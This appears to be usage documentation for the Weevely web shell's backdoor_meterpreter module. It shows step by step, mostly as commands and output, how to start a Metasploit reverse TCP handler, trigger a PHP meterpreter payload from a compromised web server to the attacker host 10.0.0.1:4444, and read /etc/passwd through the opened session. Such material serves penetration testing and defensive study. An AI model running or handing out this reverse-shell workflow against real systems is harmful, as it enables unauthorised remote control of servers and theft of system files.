Weevely has a module to spawn meterpreter sessions both with PHP and binary payloads.

## Configuration

* **Used modules**: `backdoor_meterpreter`

## Session

Make sure you have meterpreter-framework installed in your system, since weevely will call `msfvenom` to generate the payload and you'll need `msfconsole` to run the payload handler. Here we use `php/meterpreter/reverse_tcp` payload since it's directly evaluated by PHP, but also upload-and-execute Linux and Windows binary payloads are supported.

Before executing the weevely command, use a second terminal to run `msfconsole` with the parameter we expect to pass to meterpreter. 

```bash
user $ msfconsole -x "use exploit/multi/handler; set PAYLOAD php/meterpreter/reverse_tcp; set LHOST 10.0.0.1; set PORT 4444; run"
[...]
[*] Started reverse TCP handler on 10.0.0.1:4444 
[*] Starting the payload handler...
```

Now run `:backdoor_meterpreter` module in weevely.

```bash
www-data@target:/var/www/html $ :backdoor_meterpreter --help
usage: backdoor_meterpreter [-h] [-msfvenom-path MSFVENOM_PATH]
                            [-payload PAYLOAD] [-host HOST] [-lhost LHOST]
                            [-port PORT] [-rpath RPATH]

Start a meterpreter session.

optional arguments:
  -h, --help            show this help message and exit
  -msfvenom-path MSFVENOM_PATH
                        Msvenom command
  -payload PAYLOAD      Msfconsole command
  -host HOST            Remote host
  -lhost LHOST          Local host
  -port PORT            Port
  -rpath RPATH          Upload non PHP payloads in the first writable folder
                        starting from rpath

www-data@target:/var/www/html $ :backdoor_meterpreter -payload php/meterpreter/reverse_tcp -lhost 10.0.0.1
[-][meterpreter] Make sure the listener is running on another terminal as below
msfconsole -x "use exploit/multi/handler; set PAYLOAD php/meterpreter/reverse_tcp; set LHOST 10.0.0.1; set PORT 4444; run"
www-data@target:/var/www/html $ 
```

The meterpreter listener running on the other terminal will now receive the incoming session.

```bash
[*] Sending stage (33721 bytes) to 10.0.0.2
[*] Meterpreter session 1 opened (10.0.0.2:4444 -> 10.0.0.1:49682) at 2016-10-29 18:21:54 +0100
meterpreter > sysinfo
Computer    : linux
OS          : Linux linux 4.2.0-42-generic #49-Ubuntu SMP Tue Jun 28 21:26:26 UTC 2016 x86_64
Meterpreter : php/linux
meterpreter > meterpreter > cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
```
